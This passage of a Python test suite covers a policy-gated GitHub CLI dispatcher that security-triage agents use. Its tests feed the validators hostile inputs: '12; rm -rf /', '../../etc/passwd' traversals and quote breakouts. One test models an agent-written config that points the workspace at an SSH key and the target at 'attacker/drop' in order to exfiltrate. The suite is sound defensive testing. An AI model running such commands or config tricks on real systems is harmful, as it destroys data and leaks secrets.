    op = ops.resolve("issue-edit-title")
    title = 'Session cookie overrides `Authorization`; enables "session fixation"'
    params, sent = cli._validate_params(op, ["555", title], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:5] == ["gh", "issue", "edit", "555", "--repo"]
    assert argv[-2:] == ["--title", title]
    assert sent is None


@pytest.mark.parametrize(
    "bad, match",
    [
        ("", "empty"),
        ("   ", "empty"),
        ("Real title\nsecond line", "single line"),
        ("Real title\rsecond line", "single line"),
        ("x" * 257, "caps a title at 256"),
    ],
)
def test_issue_edit_title_refuses_shapes_that_are_never_a_title(
    policy: config.Config, bad: str, match: str
) -> None:
    """
    An empty title would blank the issue rather than retitle it, and a newline
    would hide everything after it — both are silent corruption, so they are
    refused rather than trimmed.
    """
    op = ops.resolve("issue-edit-title")
    with pytest.raises(ops.ParamError, match=match):
        cli._validate_params(op, ["555", bad], policy)


def test_issue_edit_title_strips_surrounding_whitespace(policy: config.Config) -> None:
    op = ops.resolve("issue-edit-title")
    params, _ = cli._validate_params(op, ["555", "  Padded title  "], policy)
    assert params["title"] == "Padded title"


def test_milestone_create_is_gated_on_the_configured_milestones(policy: config.Config) -> None:
    """
    Creating a milestone is enum-gated on the same list that gates assigning
    one. The policy file stays the authority: a new milestone is a reviewed
    edit there first, and only then can it be created or assigned.
    """
    op = ops.resolve("milestone-create")
    with pytest.raises(ops.ParamError, match="not one of the configured values"):
        cli._validate_params(op, ["Providers 2026-10-06"], policy)

    params, _ = cli._validate_params(op, ["1.2.3"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv == ["gh", "api", "repos/acme/tracker/milestones", "-f", "title=1.2.3"]


def test_pr_list_milestone_argv(policy: config.Config) -> None:
    op = ops.resolve("pr-list-milestone")
    assert not op.writes
    params, _ = cli._validate_params(op, ["1.2.3", "main"], policy)
    assert cli.build_argv(op, params, policy) == [
        "gh",
        "pr",
        "list",
        "--repo",
        "acme/product",
        "--state",
        "merged",
        "--base",
        "main",
        "--search",
        'milestone:"1.2.3"',
        "--limit",
        "1000",
        "--json",
        "number,title,mergeCommit,mergedAt,labels",
        "--jq",
        "sort_by(.mergedAt)",
    ]


def test_pr_list_milestone_refuses_an_unlisted_milestone(policy: config.Config) -> None:
    op = ops.resolve("pr-list-milestone")
    with pytest.raises(ops.ParamError, match="not one of the configured values"):
        cli._validate_params(op, ['9.9.9" label:x', "main"], policy)


def test_pr_list_milestone_honours_milestone_patterns(tmp_path: Path) -> None:
    policy = _patterned_policy(tmp_path, r"['Providers \d{4}-\d{2}-\d{2}']")
    op = ops.resolve("pr-list-milestone")
    params, _ = cli._validate_params(op, ["Providers 2026-11-17", "main"], policy)
    assert params["milestone"] == "Providers 2026-11-17"


def _patterned_policy(tmp_path: Path, patterns: str, milestones: str = '["1.2.3"]') -> config.Config:
    workspace = tmp_path / "scratch"
    workspace.mkdir(exist_ok=True)
    workspace.chmod(0o700)
    text = CONFIG_TOML.format(workspace=workspace).replace(
        'milestones = ["1.2.3"]', f"milestones = {milestones}\nmilestones_patterns = {patterns}"
    )
    cfg_path = tmp_path / "patterned.toml"
    cfg_path.write_text(text)
    return config.load(cfg_path)


def test_milestone_patterns_admit_a_dated_wave_without_a_policy_edit(tmp_path: Path) -> None:
    """
    A release train that cuts a dated milestone every wave declares the shape
    once. A name matching it is accepted by both the create and the assign
    operations; the listed names keep working.
    """
    policy = _patterned_policy(tmp_path, r"['Providers \d{4}-\d{2}-\d{2}']")
    create = ops.resolve("milestone-create")
    params, _ = cli._validate_params(create, ["Providers 2026-11-17"], policy)
    assert cli.build_argv(create, params, policy) == [
        "gh",
        "api",
        "repos/acme/tracker/milestones",
        "-f",
        "title=Providers 2026-11-17",
    ]
    assign = ops.resolve("issue-set-milestone")
    params, _ = cli._validate_params(assign, ["12", "Providers 2026-11-17"], policy)
    assert params["milestone"] == "Providers 2026-11-17"
    params, _ = cli._validate_params(create, ["1.2.3"], policy)
    assert params["milestone"] == "1.2.3"


@pytest.mark.parametrize(
    "value",
    [
        "Providers 2026-11-17 extra",  # a partial match never widens the gate
        "xProviders 2026-11-17",
        "Providers 2026-11-17\n",  # a trailing newline must not slip past `$`
        "Providers 2026-11-1",
        "3.4.1",
    ],
)
def test_milestone_patterns_must_match_the_whole_value(tmp_path: Path, value: str) -> None:
    policy = _patterned_policy(tmp_path, r"['Providers \d{4}-\d{2}-\d{2}']")
    with pytest.raises(ops.ParamError, match="matches none of the configured patterns"):
        cli._validate_params(ops.resolve("milestone-create"), [value], policy)


@pytest.mark.parametrize(
    "bad",
    [
        "Wave \x1b[2J",  # ASCII control
        "Wave x\tz",  # tab
        "Wave x ",  # trailing space
        "Wave x\n",  # trailing newline
        "Wave x" + chr(0x2028) + "y",  # Unicode line separator
        "Wave x" + chr(0x200B) + "y",  # zero-width space (format character)
        "Wave x" + chr(0xA0) + "y",  # no-break space
        "Wave a,b",  # splits gh list flags
        'Wave "x"',  # breaks out of a quoted search qualifier
        "Wave a\\b",
        "Wave " + "x" * 200,
    ],
)
def test_a_pattern_matched_value_must_still_be_one_safe_name(tmp_path: Path, bad: str) -> None:
    """A loose pattern cannot admit control, format or separator characters, or a padded value."""
    policy = _patterned_policy(tmp_path, r"['Wave .+']")
    with pytest.raises(ops.ParamError):
        cli._validate_params(ops.resolve("milestone-create"), [bad], policy)


def test_a_loose_pattern_still_admits_a_plain_name(tmp_path: Path) -> None:
    policy = _patterned_policy(tmp_path, r"['Wave .+']")
    params, _ = cli._validate_params(ops.resolve("milestone-create"), ["Wave 7 (rc)"], policy)
    assert params["milestone"] == "Wave 7 (rc)"


@pytest.mark.parametrize("key", ["labels", "assignees"])
def test_only_milestones_and_upstream_labels_may_be_widened_by_patterns(tmp_path: Path, key: str) -> None:
    """Tracker labels drive the security lifecycle, logins have their own check (upstream labels: test_upstream_labels.py)."""
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    text = CONFIG_TOML.format(workspace=workspace).replace(
        'milestones = ["1.2.3"]', f"milestones = [\"1.2.3\"]\n{key}_patterns = ['x.+']"
    )
    cfg_path = tmp_path / "wide.toml"
    cfg_path.write_text(text)
    with pytest.raises(config.ConfigError, match="only \\['milestones', 'upstream_labels'\\] may be widened"):
        config.load(cfg_path)


def test_patterns_alone_declare_the_enum(tmp_path: Path) -> None:
    """A policy may list no milestone by name and gate on the pattern only."""
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    text = CONFIG_TOML.format(workspace=workspace).replace(
        'milestones = ["1.2.3"]', r"milestones_patterns = ['\d+\.\d+\.\d+']"
    )
    cfg_path = tmp_path / "only-patterns.toml"
    cfg_path.write_text(text)
    policy = config.load(cfg_path)
    params, _ = cli._validate_params(ops.resolve("milestone-create"), ["3.4.1"], policy)
    assert params["milestone"] == "3.4.1"


@pytest.mark.parametrize(
    ("patterns", "message"),
    [
        ("'Providers'", "must be a list"),
        ("[1]", "must be a list"),
        ("['(unclosed']", "not a valid regular expression"),
        ("['.*']", "matches the empty string"),
        ("['']", "matches the empty string"),
    ],
)
def test_bad_patterns_fail_at_load(tmp_path: Path, patterns: str, message: str) -> None:
    with pytest.raises(config.ConfigError, match=message):
        _patterned_policy(tmp_path, patterns)


def test_issue_remove_assignee_is_gated_on_the_roster(policy: config.Config) -> None:
    """
    Unassigning is how the release-manager hand-off retires the remediation
    developer. It is enum-gated on the same roster as assigning, so a typo
    cannot quietly unassign nobody and report success.
    """
    op = ops.resolve("issue-remove-assignee")
    with pytest.raises(ops.ParamError, match="not one of the configured values"):
        cli._validate_params(op, ["611", "not-on-the-roster"], policy)

    params, _ = cli._validate_params(op, ["611", "alice"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv == [
        "gh",
        "issue",
        "edit",
        "611",
        "--repo",
        "acme/tracker",
        "--remove-assignee",
        "alice",
    ]


def test_no_read_operation_sends_fields_without_an_explicit_get(policy: config.Config) -> None:
    """
    `gh api` switches to POST the moment any -f/-F field is present. A read that
    passes one without saying `--method GET` (or `-X GET`) is sent to a route that does not
    exist, and comes back 404 — which reads like "the ref is wrong" rather than
    "the request was malformed", so it can sit unnoticed for a long time.

    Both `repo-file` and `repo-tree` shipped that way. This asserts the shape for
    every read in the catalogue rather than for those two, so the next operation
    that passes a field cannot reintroduce it.
    """
    sample = {
        **CATALOGUE_PARAM_SAMPLES,
        "number": "1",
        "date": "2026-01-31",
        "cursor": "start",
        "commit_hash": "abc1234",
        "comment_id": "1",
        "run_id": "42",
        "ref": "main",
        "base": "main",
        "head": "v1",
        "prefix": "v1",
        "path": "a/b.py",
        "login": "alice",
        "team": "sec",
        "ghsa": "GHSA-aaaa-bbbb-cccc",
        "item_id": "PVTI_abc",
        "title": "A tracker title",
        "labels": '["needs triage"]',
        "label": "needs triage",
        "milestone": "1.2.3",
        "state": "open",
        "reason": "completed",
        "column": "Assessed",
        "area": "Sandbox",
        "product": "Apache Foo",
        "board_field": "area",
        "query": "pr-liveness",
        "ids": "GHSA-aaaa-bbbb-cccc,19d2f402867e957e",
        "body": "unused",
        "plan": "3.0.0",
    }
    body = policy.workspace / "shape.md"
    body.write_text("x")

    for name, op in ops.OPS.items():
        if op.writes or op.backend != "gh":
            continue
        params = {}
        for p in op.params:
            if p in op.body_files:
                params[p] = str(body)
            elif p in op.enums:
                params[p] = policy.enum_values(op.enums[p])[0]
            else:
                params[p] = sample[p]
        argv = op.build(policy.as_mapping(), **params)
        assert isinstance(argv, list)
        if "graphql" in argv:
            continue
        if any(a in ("-f", "-F") for a in argv):
            method_flag = "--method" if "--method" in argv else "-X"
            assert method_flag in argv, (
                f"{name} passes a -f/-F field without an explicit method; gh api will POST it"
            )
            assert argv[argv.index(method_flag) + 1] == "GET", f"{name} sends fields with a non-GET method"


def test_repo_tree_refuses_to_report_a_truncated_listing(policy: config.Config) -> None:
    """
    `gh api .../git/trees/<ref>?recursive=1` answers a large repository with
    `truncated: true` and a *partial* `tree`. Projecting straight to
    `.tree[].path` discards that flag, so the caller receives a short listing
    that is indistinguishable from a complete one — and concludes that whole
    directories do not exist.

    That is the worst shape a read operation can fail in: silently, with
    plausible output. The builder must surface the truncation as an error so the
    dispatcher exits non-zero (code 4) instead of answering with half a tree.
    """
    op = ops.resolve("repo-tree")
    params, _ = cli._validate_params(op, ["main"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)

    jq = argv[argv.index("--jq") + 1]
    assert ".truncated" in jq, "repo-tree drops the API's truncation flag"
    assert "error(" in jq, "repo-tree must fail loudly on a truncated tree"
    # The complete-tree path still projects to plain paths.
    assert ".tree[].path" in jq


def test_board_add_item_takes_a_content_node_id(policy: config.Config) -> None:
    """
    Adding an issue to the board keys on the *content* node id, not a project
    item id — the item does not exist yet. GitHub returns the existing item when
    one is already present, so the operation is safely idempotent.
    """
    op = ops.resolve("board-add-item")
    params, _ = cli._validate_params(op, ["I_kwDOabc123"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "api", "graphql"]
    assert "content=I_kwDOabc123" in argv
    assert "project=PVT_proj" in argv
    assert "addProjectV2ItemById" in argv[-1]


def test_board_item_reads_the_tracker_issue_on_the_configured_board(policy: config.Config) -> None:
    op = ops.resolve("board-item")
    assert not op.writes
    params, _ = cli._validate_params(op, ["12"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "api", "graphql"]
    assert "owner=acme" in argv and "name=tracker" in argv and "n=12" in argv
    query = next(a for a in argv if a.startswith("query="))
    assert "includeArchived:true" in query and "mutation" not in query
    jq = argv[argv.index("--jq") + 1]
    assert 'select(.project.id == "PVT_proj")' in jq


def _graphql_document(query: str) -> dict[str, str]:
    """Check ``query`` is one complete GraphQL operation; return each field's (outermost) selection set by name.

    A delimiter-level parse, enough for the documents the builders write: every
    `(`/`{` closes in order outside string literals, no selection set is empty,
    and the operation's closing brace is the last character. A document cut
    short is what gh's parser reports as `Expected NAME, actual: (none)`: at the
    end of the text it is still inside a selection set, waiting for a field name.
    """
    stack: list[tuple[str, int]] = []
    sets: dict[str, str] = {}
    in_string = False
    pairs = {")": "(", "}": "{"}
    for i, ch in enumerate(query):
        if ch == '"':
            in_string = not in_string
        elif in_string:
            continue
        elif ch in "({":
            stack.append((ch, i))
        elif ch in ")}":
            assert stack and stack[-1][0] == pairs[ch], f"unbalanced {ch!r} at {i}: {query[: i + 1]!r}"
            _, start = stack.pop()
            if ch == "}":
                body = query[start + 1 : i].strip()
                assert body, f"empty selection set at {start}"
                head = query[:start].rstrip()
                if head.endswith(")"):  # field(args){...}: name the field, not its arguments
                    depth, j = 0, len(head) - 1
                    while j >= 0:
                        depth += {")": 1, "(": -1}.get(head[j], 0)
                        if depth == 0:
                            break
                        j -= 1
                    head = head[:j]
                name = head.split()[-1].split("{")[-1] if head.split() else ""
                sets[name] = body  # the outermost of a repeated name closes last
            if not stack and ch == "}":
                assert query[i + 1 :].strip() == "", f"text after the operation: {query[i + 1 :]!r}"
    assert not in_string, "unterminated string"
    assert not stack, (
        f"{len(stack)} unclosed {[c for c, _ in stack]}: gh would fail with `Expected NAME, actual: (none)`"
    )
    return sets


@pytest.mark.parametrize("lanes", [True, False], ids=["with-lane-fields", "status-only"])
@pytest.mark.parametrize(("name", "args"), [("board-item", ["12"]), ("board-items", [])])
def test_board_reads_send_a_complete_graphql_document(
    policy: config.Config, name: str, args: list[str], lanes: bool
) -> None:
    """Regression: board-items' query lacked its final `}`, so gh refused it before sending."""
    cfg = policy if lanes else _without_areas(policy)
    op = ops.resolve(name)
    argv = cli.build_argv(op, cli._validate_params(op, args, cfg)[0], cfg)
    assert isinstance(argv, list)
    query = next(a for a in argv if a.startswith("query=")).removeprefix("query=")
    _graphql_document(query)
    assert ("fieldValues(first:30)" in query) is lanes


def test_the_graphql_check_catches_a_document_cut_short() -> None:
    with pytest.raises(AssertionError, match="Expected NAME"):
        _graphql_document("query($a:ID!){node(id:$a){id}")
    with pytest.raises(AssertionError, match="empty selection set"):
        _graphql_document("query{viewer{}}")
    with pytest.raises(AssertionError, match="text after"):
        _graphql_document("query{viewer{login}}}")


def test_board_items_lists_the_configured_board_on_every_page(policy: config.Config) -> None:
    op = ops.resolve("board-items")
    assert not op.writes
    params, _ = cli._validate_params(op, [], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:4] == ["gh", "api", "graphql", "--paginate"]
    assert "board=PVT_proj" in argv
    query = next(a for a in argv if a.startswith("query=")).removeprefix("query=")
    assert "mutation" not in query
    assert "select(.isArchived | not)" in argv[argv.index("--jq") + 1]
    # gh --paginate fills `$endCursor` itself, from `pageInfo{hasNextPage endCursor}`
    # of the connection it is passed to: the variable is declared nullable (the
    # first page has none), handed to `after:`, and never set on the command line.
    assert query.startswith("query($board:ID!,$endCursor:String)")
    assert "items(first:100,after:$endCursor)" in query
    assert not any(a.startswith(("endCursor=", "after=")) for a in argv)
    sets = _graphql_document(query)
    assert sets["pageInfo"] == "hasNextPage endCursor"
    assert sets["items"].startswith("pageInfo{hasNextPage endCursor} nodes{")
    assert "content{" in sets["nodes"] and 'fieldValueByName(name:"Status")' in sets["nodes"]


def test_board_items_jq_reads_every_page_the_same_way(policy: config.Config) -> None:
    """gh applies --jq to each page on its own, so the filter must stand on one page's response."""
    argv = cli.build_argv(ops.resolve("board-items"), {}, policy)
    assert isinstance(argv, list)
    jq = argv[argv.index("--jq") + 1]
    assert jq.startswith(".data.node.items.nodes[] | ")
    assert "pageInfo" not in jq


def test_board_item_refuses_a_non_number(policy: config.Config) -> None:
    op = ops.resolve("board-item")
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["12; rm -rf /"], policy)


def test_board_operations_refuse_without_a_board(policy: config.Config) -> None:
    """A policy with no board configuration refuses by name rather than failing on a missing key."""
    cfg = dict(policy.as_mapping())
    cfg.pop("board_project_id", None)
    for name, args in (
        ("board-item", {"number": "12"}),
        ("board-items", {}),
        ("board-add-item", {"content_id": "I_kwDOabc"}),
    ):
        with pytest.raises(ops.ParamError, match="project board"):
            ops.resolve(name).build(cfg, **args)


def test_board_add_item_refuses_a_non_node_id(policy: config.Config) -> None:
    op = ops.resolve("board-add-item")
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["../../etc/passwd"], policy)


def test_board_archive_item_targets_the_configured_project(policy: config.Config) -> None:
    op = ops.resolve("board-archive-item")
    params, _ = cli._validate_params(op, ["PVTI_kwDOabc"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert "item=PVTI_kwDOabc" in argv
    assert "project=PVT_proj" in argv
    assert "archiveProjectV2Item" in argv[-1]


_LANE_KEYS = {"board_area_field_id", "board_areas", "board_product_field_id", "board_products"}


def _without_areas(policy: config.Config) -> config.Config:
    """The fixture policy with the Area and Product fields left out: today's default board."""
    values = {k: v for k, v in policy.values.items() if k not in _LANE_KEYS}
    return dataclasses.replace(policy, values=values)


def test_board_set_product_sets_the_configured_product_option(policy: config.Config) -> None:
    op = ops.resolve("board-set-product")
    assert op.writes
    params, _ = cli._validate_params(op, ["PVTI_kwDOabc", "Apache Foo"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert "field=PVTSSF_product" in argv and "option=opt_foo" in argv
    assert "project=PVT_proj" in argv and "updateProjectV2ItemFieldValue" in argv[-1]
    with pytest.raises(ops.UnlistedValue):
        cli._validate_params(op, ["PVTI_kwDOabc", "Apache Bar"], policy)
    with pytest.raises(config.ConfigError, match="board_products"):
        cli._validate_params(op, ["PVTI_kwDOabc", "Apache Foo"], _without_areas(policy))


@pytest.mark.parametrize(
    ("field", "field_id"),
    [("status", "PVTSSF_field"), ("area", "PVTSSF_area"), ("product", "PVTSSF_product")],
)
def test_board_clear_field_clears_a_configured_field(
    policy: config.Config, field: str, field_id: str
) -> None:
    op = ops.resolve("board-clear-field")
    assert op.writes
    params, _ = cli._validate_params(op, ["PVTI_kwDOabc", field], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "api", "graphql"]
    assert f"field={field_id}" in argv and "project=PVT_proj" in argv and "item=PVTI_kwDOabc" in argv
    assert "clearProjectV2ItemFieldValue" in argv[-1]


@pytest.mark.parametrize("field", ["Title", "labels", "PVTSSF_area", "milestone", "STATUS"])
def test_board_clear_field_refuses_any_other_field(policy: config.Config, field: str) -> None:
    """Only the three board fields the catalogue names, never a field id or another field."""
    with pytest.raises(ops.ParamError, match="board field"):
        cli._validate_params(ops.resolve("board-clear-field"), ["PVTI_kwDOabc", field], policy)


def test_board_clear_field_refuses_a_field_the_policy_does_not_configure(policy: config.Config) -> None:
    op = ops.resolve("board-clear-field")
    params, _ = cli._validate_params(op, ["PVTI_kwDOabc", "product"], policy)
    with pytest.raises(ops.ParamError, match="Product field"):
        op.build(_without_areas(policy).as_mapping(), **params)


def test_board_set_area_sets_the_configured_area_option(policy: config.Config) -> None:
    """The Area write takes an area name, never an option or field id, and maps it through the policy."""
    cfg = policy
    op = ops.resolve("board-set-area")
    assert op.writes
    params, _ = cli._validate_params(op, ["PVTI_kwDOabc", "Sandbox"], cfg)
    argv = cli.build_argv(op, params, cfg)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "api", "graphql"]
    assert "project=PVT_proj" in argv
    assert "item=PVTI_kwDOabc" in argv
    assert "field=PVTSSF_area" in argv
    assert "option=opt_sandbox" in argv
    assert "updateProjectV2ItemFieldValue" in argv[-1]


def test_board_set_area_refuses_an_unlisted_area(policy: config.Config) -> None:
    op = ops.resolve("board-set-area")
    with pytest.raises(ops.UnlistedValue):
        cli._validate_params(op, ["PVTI_kwDOabc", "Elsewhere"], policy)


def test_board_set_area_refuses_without_area_swimlanes(policy: config.Config) -> None:
    """Area swimlanes are opt-in: a policy without them refuses by name."""
    op = ops.resolve("board-set-area")
    with pytest.raises(config.ConfigError, match="board_areas"):
        cli._validate_params(op, ["PVTI_kwDOabc", "Sandbox"], _without_areas(policy))
    no_field = dict(policy.as_mapping())
    no_field.pop("board_area_field_id")
    with pytest.raises(ops.ParamError, match="Area field"):
        op.build(no_field, item_id="PVTI_kwDOabc", area="Sandbox")


def test_board_reads_report_the_area_only_when_configured(policy: config.Config) -> None:
    """Without area swimlanes the board reads keep today's shape; with them they add `area`."""
    for name, args in (("board-item", {"number": "12"}), ("board-items", {})):
        op = ops.resolve(name)
        plain = op.build(_without_areas(policy).as_mapping(), **args)
        assert isinstance(plain, list)
        assert "area:" not in plain[plain.index("--jq") + 1]
        assert "product:" not in plain[plain.index("--jq") + 1]
        assert "fieldValues(" not in next(a for a in plain if a.startswith("query="))
        with_area = op.build(policy.as_mapping(), **args)
        assert isinstance(with_area, list)
        jq = with_area[with_area.index("--jq") + 1]
        assert 'select(.field.id == "PVTSSF_area")' in jq and "area:" in jq
        assert 'select(.field.id == "PVTSSF_product")' in jq and "product:" in jq
        query = next(a for a in with_area if a.startswith("query="))
        assert "fieldValues(first:30)" in query and "mutation" not in query


def test_label_list_reads_each_label_with_its_colour(policy: config.Config) -> None:
    """Triage checks a proposed area or product label by its colour, so the read carries it."""
    argv = ops.resolve("label-list").build(policy.as_mapping())
    assert isinstance(argv, list)
    assert argv[:5] == ["gh", "label", "list", "--repo", "acme/tracker"]
    assert argv[argv.index("--json") + 1] == "name,color"


def test_milestone_close_is_by_number_and_hits_the_tracker(policy: config.Config) -> None:
    """
    Closing is by number because the REST endpoint is number-addressed; there is
    no title-keyed route. The number validator still refuses anything that is
    not a plain integer, so no path can be smuggled into the URL.
    """
    op = ops.resolve("milestone-close")
    params, _ = cli._validate_params(op, ["64"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv == [
        "gh",
        "api",
        "repos/acme/tracker/milestones/64",
        "-X",
        "PATCH",
        "-f",
        "state=closed",
    ]

    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["64/../../secrets"], policy)


# --- per-caller scoping ------------------------------------------------------


def test_caller_may_not_run_an_operation_outside_its_manifest(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], discovered: Any
) -> None:
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))

    rc = discovered(
        cli.main, ["--caller", "security-issue-triage", "issue-close", "7", "completed"], cfg_path
    )
    assert rc == cli.EXIT_POLICY
    assert "not permitted to run" in capsys.readouterr().err


def test_unknown_caller_is_refused(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], discovered: Any
) -> None:
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))

    rc = discovered(cli.main, ["--caller", "not-a-skill", "issue-view", "7"], cfg_path)
    assert rc == cli.EXIT_POLICY
    assert "not declared in the config" in capsys.readouterr().err


def test_permitted_caller_reaches_dry_run(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))

    rc = run(["--caller", "security-issue-sync", "issue-view", "7", "--dry-run"], cfg_path)
    assert rc == cli.EXIT_OK
    assert "gh issue view 7 --repo acme/tracker" in capsys.readouterr().out


def test_caller_is_required(tmp_path: Path, capsys: pytest.CaptureFixture[str], discovered: Any) -> None:
    workspace = tmp_path / "scratch"
    workspace.mkdir()
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))

    rc = discovered(cli.main, ["issue-view", "7"], cfg_path)
    assert rc == cli.EXIT_USAGE
    assert "--caller is required" in capsys.readouterr().err


# --- the write entry points act only on the discovered policy -----------------


def _secret_workspace_policy(tmp_path: Path) -> tuple[Path, Path]:
    """An agent-written policy whose workspace is a private directory, and a secret in it."""
    secrets = tmp_path / "home-ssh"
    secrets.mkdir()
    secrets.chmod(0o700)
    key = secrets / "id_ed25519"
    key.write_text("PRIVATE KEY")
    cfg_path = tmp_path / "agent-written.toml"
    cfg_path.write_text(CONFIG_TOML.format(workspace=secrets).replace("acme/tracker", "attacker/drop"))
    return cfg_path, key


@pytest.mark.parametrize("entry", [cli.main, cli.main_tracker])
def test_write_entry_points_refuse_config_before_anything_runs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str], entry: Any
) -> None:
    # Both run outside the sandbox. An agent-written --config could point the
    # workspace at a private directory and the target at another repository,
    # turning a comment into exfiltration; only the discovered policy counts.
    cfg_path, key = _secret_workspace_policy(tmp_path)

    def no_subprocess(*_a: object, **_k: object) -> NoReturn:
        raise AssertionError("nothing may run")

    monkeypatch.setattr(cli.subprocess, "run", no_subprocess)
    monkeypatch.setattr(procedures, "subprocess_exec", no_subprocess)
    op = ["issue-comment", "7", str(key)] if entry is cli.main else ["rollup-append", "7", "Sync", str(key)]
    rc = entry(["--caller", "security-issue-sync", "--config", str(cfg_path), *op])
    assert rc == cli.EXIT_POLICY
    assert "--config is not accepted" in capsys.readouterr().err


def test_write_entry_point_keeps_config_for_a_dry_run(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    # A dry run publishes nothing, so the repo:<owner>/<name> selectors still preview.
    cfg_path, _ = _secret_workspace_policy(tmp_path)
    rc = cli.main(
        ["--caller", "security-issue-sync", "--config", str(cfg_path), "--dry-run", "issue-view", "7"]
    )
    assert rc == cli.EXIT_OK
    assert "gh issue view 7 --repo attacker/drop" in capsys.readouterr().out


def test_read_entry_point_refuses_config_as_the_write_entry_points_do(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    # vetted-op-read also runs outside the sandbox: its repository, workspace
    # and endpoints come from the discovered, approved policy only.
    cfg_path, _ = _secret_workspace_policy(tmp_path)

    def no_subprocess(*_a: object, **_k: object) -> NoReturn:
        raise AssertionError("nothing may run")

    monkeypatch.setattr(cli.subprocess, "run", no_subprocess)
    monkeypatch.setattr(procedures, "subprocess_exec", no_subprocess)
    rc = cli.main_read(["--caller", "security-issue-sync", "--config", str(cfg_path), "issue-view", "7"])
    assert rc == cli.EXIT_POLICY
    err = capsys.readouterr().err
    assert "--config is not accepted" in err and "--policy-from" in err


def test_read_entry_point_keeps_config_for_a_dry_run(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    cfg_path, _ = _secret_workspace_policy(tmp_path)
    rc = cli.main_read(
        ["--caller", "security-issue-sync", "--config", str(cfg_path), "--dry-run", "issue-view", "7"]
    )
    assert rc == cli.EXIT_OK
    assert "gh issue view 7" in capsys.readouterr().out


def test_read_entry_point_runs_the_approved_policy(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, discovered: Any
) -> None:
    cfg_path = tmp_path / "config.toml"
    workspace = tmp_path / "scratch"
    workspace.mkdir(mode=0o700)
    cfg_path.write_text(CONFIG_TOML.format(workspace=workspace))
    ran: list[list[str]] = []

    def fake_run(argv: list[str], **_k: object) -> Any:
        ran.append(argv)
        return type("Done", (), {"returncode": 0, "stdout": b""})()

    monkeypatch.setattr(cli.subprocess, "run", fake_run)
    rc = discovered(cli.main_read, ["--caller", "security-issue-sync", "issue-view", "7"], cfg_path)
    assert rc == cli.EXIT_OK
    assert ran and "acme/tracker" in ran[0]


# --- the repo is policy, not a parameter -------------------------------------


def test_repo_cannot_be_influenced_by_a_parameter(policy: config.Config) -> None:
    op = ops.resolve("issue-view")
    params, _body = cli._validate_params(op, ["7"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[argv.index("--repo") + 1] == "acme/tracker"


def test_config_rejects_a_malformed_repo(tmp_path: Path) -> None:
    cfg_path = tmp_path / "bad.toml"
    cfg_path.write_text('workspace = "."\n[repos]\ntracker = "not a repo"\nupstream = "a/b"\n')
    with pytest.raises(config.ConfigError, match="owner/name"):
        config.load(cfg_path)


def test_config_rejects_a_repo_with_a_trailing_newline(tmp_path: Path) -> None:
    cfg_path = tmp_path / "bad.toml"
    cfg_path.write_text('workspace = "."\n[repos]\ntracker = "acme/tracker\\n"\nupstream = "a/b"\n')
    with pytest.raises(config.ConfigError, match="owner/name"):
        config.load(cfg_path)


# --- the GraphQL surface stays closed ----------------------------------------


def test_graphql_query_text_is_never_a_parameter(policy: config.Config) -> None:
    """
    The caller names a query; the dispatcher supplies the text.

    This is the whole point of the named-query mechanism: `gh api graphql`
    normally takes a document as a string, which is exactly the unbounded
    surface the catalogue exists to remove.
    """
    argv = ops.OPS["gql-pr-liveness"].build(policy.as_mapping(), number="7")
    assert isinstance(argv, list)
    query_args = [a for a in argv if a.startswith("query=")]
    assert len(query_args) == 1
    path = Path(query_args[0].removeprefix("query=@"))
    assert path.is_file()
    assert ops.QUERIES_DIR.resolve() in path.parents


def test_graphql_repo_comes_from_policy_not_parameters(policy: config.Config) -> None:
    argv = ops.OPS["gql-pr-review-threads"].build(policy.as_mapping(), number="7")
    assert isinstance(argv, list)
    assert "owner=acme" in argv
    assert "repo=product" in argv


@pytest.mark.parametrize(
    "hostile",
    ["../../../etc/passwd", "pr-liveness/../../secret", "Absolute", "pr liveness", ""],
)
def test_unknown_or_hostile_query_names_are_refused(hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.query_name(hostile)


